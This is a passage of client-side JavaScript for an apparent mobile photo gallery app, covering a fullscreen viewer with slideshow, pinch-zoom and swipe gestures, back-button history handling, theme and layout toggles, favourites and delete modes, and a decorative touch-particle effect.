        if (token === slideToken && isSlideshowPlaying) restartSlideshowTimer();
    });
}

function openViewerAt(index, autoplay = false) {
    if (!allImageKeys.length || !viewerModal) return;
    viewerModal.classList.remove('ui-hidden');
    viewerModal.classList.add('active');
    document.body.style.overflow = 'hidden';
    resetZoom(false);
    isSlideshowPlaying = autoplay && allImageKeys.length > 1;
    updatePlayUI();

    currentSlide = ((index % allImageKeys.length) + allImageKeys.length) % allImageKeys.length;
    const key = allImageKeys[currentSlide];
    const token = ++slideToken;
    const mainEl = viewerImgSlots[activeSlot];
    const altEl = viewerImgSlots[activeSlot === 0 ? 1 : 0];
    if (mainEl && altEl) {
        altEl.classList.remove('visible', 'ken-burns');
        altEl.src = '';
        mainEl.classList.remove('ken-burns');
        // Immediately show already-cached blob URL if available (0ms!)
        const instantUrl = blobUrlCache.get(key);
        if (instantUrl) {
            mainEl.src = instantUrl;
            mainEl.classList.add('visible');
            if (isSlideshowPlaying) {
                void mainEl.offsetWidth;
                mainEl.classList.add('ken-burns');
            }
        } else {
            resolveImageUrl(key).then(resolvedUrl => {
                if (token !== slideToken) return;
                mainEl.src = resolvedUrl;
                mainEl.classList.add('visible');
                if (isSlideshowPlaying) {
                    void mainEl.offsetWidth;
                    mainEl.classList.add('ken-burns');
                }
            }).catch(() => {
                if (token !== slideToken) return;
                mainEl.src = imageUrlForKey(key);
                mainEl.classList.add('visible');
            });
        }
    }
    updateViewerCounter();
    updateViewerFavButton();
    if (isSlideshowPlaying) {
        preloadImageKey(allImageKeys[(currentSlide + 1) % allImageKeys.length]);
        restartSlideshowTimer();
    }
    history.pushState({ modal: true }, '');
}

// Keep original helper signature compatible
function openFullscreen(src) {
    const foundIdx = allImageKeys.findIndex(k => imageUrlForKey(k) === src);
    if (foundIdx >= 0) {
        openViewerAt(foundIdx, false);
    } else if (viewerModal && viewerImgSlots[0]) {
        viewerModal.classList.add('active');
        viewerImgSlots[0].src = src;
        viewerImgSlots[0].classList.add('visible');
        history.pushState({ modal: true }, '');
    }
}

function closeFullscreen() {
    clearTimeout(slideTimer);
    isSlideshowPlaying = false;
    slideToken++;
    updatePlayUI();
    resetProgressBar();
    if (viewerModal && viewerModal.classList.contains('active')) {
        viewerModal.classList.remove('active', 'ui-hidden', 'is-zoomed');
        document.body.style.overflow = '';
        resetZoom(false);
        setTimeout(() => {
            if (!viewerModal.classList.contains('active')) {
                viewerImgSlots.forEach(img => {
                    if (img) {
                        img.classList.remove('ken-burns');
                        img.src = '';
                    }
                });
            }
        }, 320);
    }
}

safeClick('slideshow-btn', () => {
    if (allImageKeys.length === 0) return alert("No photos to play!");
    openViewerAt(0, true);
});
safeClick('close-modal-btn', () => {
    closeFullscreen();
    if (history.state && history.state.modal) {
        suppressNextPop = true;
        history.back();
    }
});

let lastBackTime = 0;
let suppressNextPop = false;

function exitDeleteMode() {
    document.body.classList.remove('delete-mode');
    navDelete?.classList.remove('danger', 'active');
    selectedForDelete = [];
    updateBulkBar();
    document.querySelectorAll('.img-wrapper.selected').forEach(el => el.classList.remove('selected'));
    document.getElementById('nav-home')?.classList.toggle('active', !showFavsOnly);
    document.getElementById('nav-favs')?.classList.toggle('active', showFavsOnly);
}

function goToGalleryHome() {
    document.body.classList.remove('delete-mode');
    showFavsOnly = false;
    navDelete?.classList.remove('danger', 'active');
    document.getElementById('nav-favs')?.classList.remove('active');
    document.getElementById('nav-home')?.classList.add('active');
    selectedForDelete = [];
    updateBulkBar();
    renderGallery(false);
}

function ensureGalleryHistoryGuard() {
    try {
        if (!history.state || !history.state.appGuard) {
            history.pushState({ appGuard: true }, '');
        }
    } catch (e) {}
}

function handleBackNavigation(fromPopState = false) {
    // 1. Fullscreen viewer / slideshow -> back to Gallery
    if (viewerModal && viewerModal.classList.contains('active')) {
        closeFullscreen();
        if (!fromPopState && history.state && history.state.modal) {
            suppressNextPop = true;
            history.back();
        }
        return true;
    }
    // 2. Select / Delete mode -> back to normal Gallery
    if (document.body.classList.contains('delete-mode')) {
        exitDeleteMode();
        if (!fromPopState) ensureGalleryHistoryGuard();
        return true;
    }
    // 3. Favorites view -> back to Home Gallery
    if (showFavsOnly) {
        goToGalleryHome();
        if (!fromPopState) ensureGalleryHistoryGuard();
        return true;
    }
    // 4. Already on Gallery Home or Entry screen -> require double-back within 2s to exit
    const galleryScreen = document.getElementById('gallery-screen');
    const entryScreen = document.getElementById('entry-screen');
    const onRoot = (galleryScreen && galleryScreen.classList.contains('active-screen')) ||
                   (entryScreen && entryScreen.classList.contains('active-screen'));
    if (onRoot) {
        const now = Date.now();
        if (now - lastBackTime > 2000) {
            lastBackTime = now;
            showToast('আবার ব্যাক চাপলে বের হবে');
            try { history.pushState({ appGuard: true }, ''); } catch (e) {}
            return true;
        }
    }
    return false;
}

window.addEventListener('popstate', () => {
    if (suppressNextPop) {
        suppressNextPop = false;
        return;
    }
    handleBackNavigation(true);
});

// Hook Capacitor Android native back button (@capacitor/app) reliably
let capBackBound = false;
function initCapacitorBackButton() {
    if (capBackBound) return;
    try {
        const capApp = window.Capacitor && window.Capacitor.Plugins && window.Capacitor.Plugins.App;
        if (capApp && typeof capApp.addListener === 'function') {
            capBackBound = true;
            capApp.addListener('backButton', () => {
                const handled = handleBackNavigation(false);
                if (!handled && typeof capApp.exitApp === 'function') {
                    capApp.exitApp();
                }
            });
        }
    } catch (e) {}
}
initCapacitorBackButton();
document.addEventListener('DOMContentLoaded', initCapacitorBackButton, { once: true });
window.addEventListener('load', initCapacitorBackButton, { once: true });

// Seed initial guard entry so single Back stays safely in Gallery
ensureGalleryHistoryGuard();

safeClick('viewer-prev-btn', () => {
    if (!allImageKeys.length) return;
    showSlide(currentSlide - 1, isSlideshowPlaying);
});
safeClick('viewer-next-btn', () => {
    if (!allImageKeys.length) return;
    showSlide(currentSlide + 1, isSlideshowPlaying);
});
safeClick('viewer-fav-btn', () => {
    const key = allImageKeys[currentSlide];
    if (key) toggleFavorite(key);
});
safeClick('zoom-in-btn', () => setZoom(zoomScale * 1.45, null, null, true));
safeClick('zoom-out-btn', () => setZoom(zoomScale / 1.45, null, null, true));
safeClick('zoom-reset-btn', () => resetZoom(true));
safeClick('viewer-play-btn', () => {
    if (allImageKeys.length <= 1) return showToast('Add more photos for slideshow');
    if (isSlideshowPlaying) pauseSlideshow(false);
    else startSlideshow();
});
safeClick('viewer-speed-btn', () => {
    slideSpeedIdx = (slideSpeedIdx + 1) % SLIDE_SPEEDS.length;
    updatePlayUI();
    showToast(`Slideshow speed: ${SLIDE_SPEEDS[slideSpeedIdx] / 1000}s`);
    if (isSlideshowPlaying) restartSlideshowTimer();
});

// Pointer gestures: pinch-to-zoom, pan when zoomed, swipe left/right/down when 1x, double-tap zoom
if (viewerStage) {
    const activePointers = new Map();
    let pinchStartDist = 0;
    let pinchStartScale = 1;
    let dragStartX = 0;
    let dragStartY = 0;
    let dragOriginPanX = 0;
    let dragOriginPanY = 0;
    let hasMoved = false;
    let lastTapTime = 0;
    let singleTapTimer = null;

    const getPinchInfo = () => {
        const pts = Array.from(activePointers.values());
        const dx = pts[1].clientX - pts[0].clientX;
        const dy = pts[1].clientY - pts[0].clientY;
        return {
            dist: Math.hypot(dx, dy),
            cx: (pts[0].clientX + pts[1].clientX) / 2,
            cy: (pts[0].clientY + pts[1].clientY) / 2
        };
    };

    viewerStage.addEventListener('pointerdown', (e) => {
        if (!viewerModal?.classList.contains('active')) return;
        if (e.pointerType === 'mouse' && e.button !== 0) return;
        viewerStage.setPointerCapture?.(e.pointerId);
        activePointers.set(e.pointerId, { clientX: e.clientX, clientY: e.clientY });
        hasMoved = false;

        if (activePointers.size === 2) {
            clearTimeout(singleTapTimer);
            const info = getPinchInfo();
            pinchStartDist = info.dist;
            pinchStartScale = zoomScale;
            if (isSlideshowPlaying) pauseSlideshow(true);
            zoomLayer?.classList.add('is-dragging');
        } else if (activePointers.size === 1) {
            dragStartX = e.clientX;
            dragStartY = e.clientY;
            dragOriginPanX = panX;
            dragOriginPanY = panY;
            swipeOffsetX = 0;
            swipeOffsetY = 0;
            zoomLayer?.classList.add('is-dragging');
        }
    });

    viewerStage.addEventListener('pointermove', (e) => {
        if (!activePointers.has(e.pointerId)) return;
        activePointers.set(e.pointerId, { clientX: e.clientX, clientY: e.clientY });

        if (activePointers.size === 2 && pinchStartDist > 0) {
            hasMoved = true;
            const info = getPinchInfo();
            const targetScale = pinchStartScale * (info.dist / pinchStartDist);
            setZoom(targetScale, info.cx, info.cy, false);
        } else if (activePointers.size === 1) {
            const dx = e.clientX - dragStartX;
            const dy = e.clientY - dragStartY;
            if (Math.hypot(dx, dy) > 8) hasMoved = true;

            if (zoomScale > 1.02) {
                panX = dragOriginPanX + dx;
                panY = dragOriginPanY + dy;
                applyViewerTransform(false);
            } else if (hasMoved) {
                if (Math.abs(dx) >= Math.abs(dy)) {
                    swipeOffsetX = dx * 0.85;
                    swipeOffsetY = 0;
                } else if (dy > 0) {
                    swipeOffsetX = 0;
                    swipeOffsetY = dy * 0.85;
                }
                applyViewerTransform(false);
            }
        }
    });

    const handlePointerEnd = (e) => {
        if (!activePointers.has(e.pointerId)) return;
        const wasSingle = activePointers.size === 1;
        activePointers.delete(e.pointerId);

        if (activePointers.size === 0) {
            zoomLayer?.classList.remove('is-dragging');
        }

        if (wasSingle && activePointers.size === 0) {
            if (zoomScale <= 1.02 && hasMoved) {
                if (swipeOffsetX < -65 && allImageKeys.length > 1) {
                    swipeOffsetX = 0;
                    swipeOffsetY = 0;
                    applyViewerTransform(false);
                    showSlide(currentSlide + 1, isSlideshowPlaying);
                } else if (swipeOffsetX > 65 && allImageKeys.length > 1) {
                    swipeOffsetX = 0;
                    swipeOffsetY = 0;
                    applyViewerTransform(false);
                    showSlide(currentSlide - 1, isSlideshowPlaying);
                } else if (swipeOffsetY > 110) {
                    swipeOffsetX = 0;
                    swipeOffsetY = 0;
                    closeFullscreen();
                    if (history.state && history.state.modal) history.back();
                } else {
                    swipeOffsetX = 0;
                    swipeOffsetY = 0;
                    applyViewerTransform(true);
                }
            } else if (!hasMoved) {
                const now = Date.now();
                if (now - lastTapTime < 280) {
                    clearTimeout(singleTapTimer);
                    lastTapTime = 0;
                    if (zoomScale > 1.1) resetZoom(true);
                    else setZoom(2.5, e.clientX, e.clientY, true);
                } else {
                    lastTapTime = now;
                    singleTapTimer = setTimeout(() => {
                        viewerModal?.classList.toggle('ui-hidden');
                    }, 260);
                }
            } else {
                applyViewerTransform(true);
            }
        } else if (activePointers.size === 1) {
            const [remaining] = activePointers.values();
            dragStartX = remaining.clientX;
            dragStartY = remaining.clientY;
            dragOriginPanX = panX;
            dragOriginPanY = panY;
            pinchStartDist = 0;
        }
    };

    viewerStage.addEventListener('pointerup', handlePointerEnd);
    viewerStage.addEventListener('pointercancel', handlePointerEnd);

    // Desktop mouse wheel zoom
    viewerStage.addEventListener('wheel', (e) => {
        if (!viewerModal?.classList.contains('active')) return;
        e.preventDefault();
        const factor = e.deltaY < 0 ? 1.2 : 1 / 1.2;
        setZoom(zoomScale * factor, e.clientX, e.clientY, false);
    }, { passive: false });
}

// Desktop keyboard navigation
document.addEventListener('keydown', (e) => {
    if (!viewerModal?.classList.contains('active')) return;
    if (e.key === 'Escape') {
        closeFullscreen();
        if (history.state && history.state.modal) { suppressNextPop = true; history.back(); }
    } else if (e.key === 'ArrowRight') {
        showSlide(currentSlide + 1, isSlideshowPlaying);
    } else if (e.key === 'ArrowLeft') {
        showSlide(currentSlide - 1, isSlideshowPlaying);
    } else if (e.key === '+' || e.key === '=') {
        setZoom(zoomScale * 1.35, null, null, true);
    } else if (e.key === '-') {
        setZoom(zoomScale / 1.35, null, null, true);
    } else if (e.key === '0') {
        resetZoom(true);
    } else if (e.key === ' ') {
        e.preventDefault();
        if (isSlideshowPlaying) pauseSlideshow(false);
        else startSlideshow();
    }
});

/* =========================================================
   THEME, LAYOUT & NAVIGATION
========================================================= */
let themeVeilTimer = null;
function changeTheme() {
    const prevColor = themeColors[themeIdx] || themeColors[0];
    const veil = document.getElementById('theme-veil');
    const nextIdx = (themeIdx + 1) % themes.length;

    const swapClass = () => {
        document.body.classList.add('theme-changing');
        document.body.classList.remove(...themes);
        themeIdx = nextIdx;
        document.body.classList.add(themes[themeIdx]);
        localStorage.setItem('savedTheme', themeIdx);
        syncMetaThemeColor();
        showToast(`Theme: ${themeLabels[themeIdx]}`);
    };

    if (veil) {
        clearTimeout(themeVeilTimer);
        veil.className = 'theme-veil active';
        veil.style.background = prevColor;
        // Force opacity 1 before swapping underneath
        void veil.offsetWidth;
        swapClass();
        requestAnimationFrame(() => {
            document.body.classList.remove('theme-changing');
            requestAnimationFrame(() => {
                veil.className = 'theme-veil fade-out';
                themeVeilTimer = setTimeout(() => {
                    veil.className = 'theme-veil';
                }, 520);
            });
        });
    } else {
        swapClass();
        requestAnimationFrame(() => {
            requestAnimationFrame(() => document.body.classList.remove('theme-changing'));
        });
    }
}
safeClick('theme-toggle', changeTheme);

let layoutSwapTimer = null;
safeClick('layout-toggle', () => {
    if (!galleryContainer) return;
    clearTimeout(layoutSwapTimer);
    layoutIdx = (layoutIdx + 1) % layouts.length;
    localStorage.setItem('savedLayout', layoutIdx);
    showToast(`Grid: ${layoutLabels[layoutIdx]}`);
    galleryContainer.classList.add('layout-changing');
    layoutSwapTimer = setTimeout(() => {
        galleryContainer.className = `${layouts[layoutIdx]} layout-changing`;
        renderGallery(false);
        requestAnimationFrame(() => {
            requestAnimationFrame(() => galleryContainer.classList.remove('layout-changing'));
        });
    }, 180);
});

const navDelete = document.getElementById('nav-delete');
safeClick('nav-delete', () => {
    document.body.classList.toggle('delete-mode');
    const isDeleteMode = document.body.classList.contains('delete-mode');
    if (navDelete) { navDelete.classList.toggle('danger', isDeleteMode); navDelete.classList.toggle('active', isDeleteMode); }
    selectedForDelete = []; updateBulkBar();
    document.querySelectorAll('.img-wrapper.selected').forEach(el => el.classList.remove('selected'));
    if (isDeleteMode) {
        document.getElementById('nav-home')?.classList.remove('active');
        document.getElementById('nav-favs')?.classList.remove('active');
        try { history.pushState({ view: 'select', appGuard: true }, ''); } catch (e) {}
    } else {
        document.getElementById('nav-home')?.classList.toggle('active', !showFavsOnly);
        document.getElementById('nav-favs')?.classList.toggle('active', showFavsOnly);
    }
});
safeClick('nav-home', () => { goToGalleryHome(); });
safeClick('nav-favs', () => {
    document.body.classList.remove('delete-mode');
    showFavsOnly = true;
    navDelete?.classList.remove('danger', 'active');
    document.getElementById('nav-home')?.classList.remove('active');
    document.getElementById('nav-favs')?.classList.add('active');
    selectedForDelete = []; updateBulkBar(); renderGallery(false);
    try { history.pushState({ view: 'favs', appGuard: true }, ''); } catch (e) {}
});
safeClick('nav-admin', () => {
    try { sessionStorage.setItem('skipLock', 'true'); } catch (e) {}
});

if ('serviceWorker' in navigator) { navigator.serviceWorker.register('sw.js').catch(err => console.log('SW failed:', err)); }

(function initTouchEffect() {
    const canvas = document.createElement('canvas');
    canvas.id = 'magic-touch-canvas';
    canvas.style.cssText = 'position:fixed;top:0;left:0;width:100vw;height:100vh;pointer-events:none;z-index:9999;';
    document.body.appendChild(canvas);
    const ctx = canvas.getContext('2d');
    let w = canvas.width = window.innerWidth, h = canvas.height = window.innerHeight;
    window.addEventListener('resize', () => { w = canvas.width = window.innerWidth; h = canvas.height = window.innerHeight; }, { passive: true });
    const particles = [];
    const colors = ['#ff4f81', '#ff9dd0', '#ffffff', '#ffdce8'];
    const MAX_PARTICLES = 48;
    let rafId = null;

    class Particle {
        constructor(x, y) { this.x = x; this.y = y; this.size = Math.random() * 3 + 1.5; this.speedX = Math.random() * 2 - 1; this.speedY = Math.random() * -1.5 - 0.5; this.color = colors[Math.floor(Math.random() * colors.length)]; this.life = 1; this.decay = Math.random() * 0.025 + 0.02; this.isHeart = Math.random() > 0.78; }
        update() { this.x += this.speedX; this.y += this.speedY; this.life -= this.decay; this.size *= 0.95; }
        draw() { ctx.globalAlpha = Math.max(0, this.life); if (this.isHeart) { ctx.fillStyle = this.color; ctx.font = `${this.size * 3.5}px Arial`; ctx.fillText('❤', this.x, this.y); } else { ctx.fillStyle = this.color; ctx.beginPath(); ctx.arc(this.x, this.y, this.size, 0, Math.PI * 2); ctx.fill(); } }
    }
    function animate() {
        ctx.clearRect(0, 0, w, h);
        for (let i = particles.length - 1; i >= 0; i--) {
            particles[i].update();
            particles[i].draw();
            if (particles[i].life <= 0 || particles[i].size <= 0.1) particles.splice(i, 1);
        }
        if (particles.length > 0) {
            rafId = requestAnimationFrame(animate);
        } else {
            ctx.clearRect(0, 0, w, h);
            rafId = null;
        }
    }
    const isLockVisible = () => {
        const lockEl = document.getElementById('pinLock');
        return lockEl && lockEl.style.display !== 'none' && !lockEl.classList.contains('hidden');
    };
    const addParticles = (x, y, count = 1) => {
        if (isLockVisible()) return;
        for (let i = 0; i < count && particles.length < MAX_PARTICLES; i++) {
            particles.push(new Particle(x, y));
        }
        if (!rafId && particles.length > 0) rafId = requestAnimationFrame(animate);
    };
    window.addEventListener('pointermove', (e) => { if (e.pointerType !== 'touch' || particles.length < 20) addParticles(e.clientX, e.clientY, 1); }, { passive: true });
    window.addEventListener('pointerdown', (e) => addParticles(e.clientX, e.clientY, 4), { passive: true });
})();
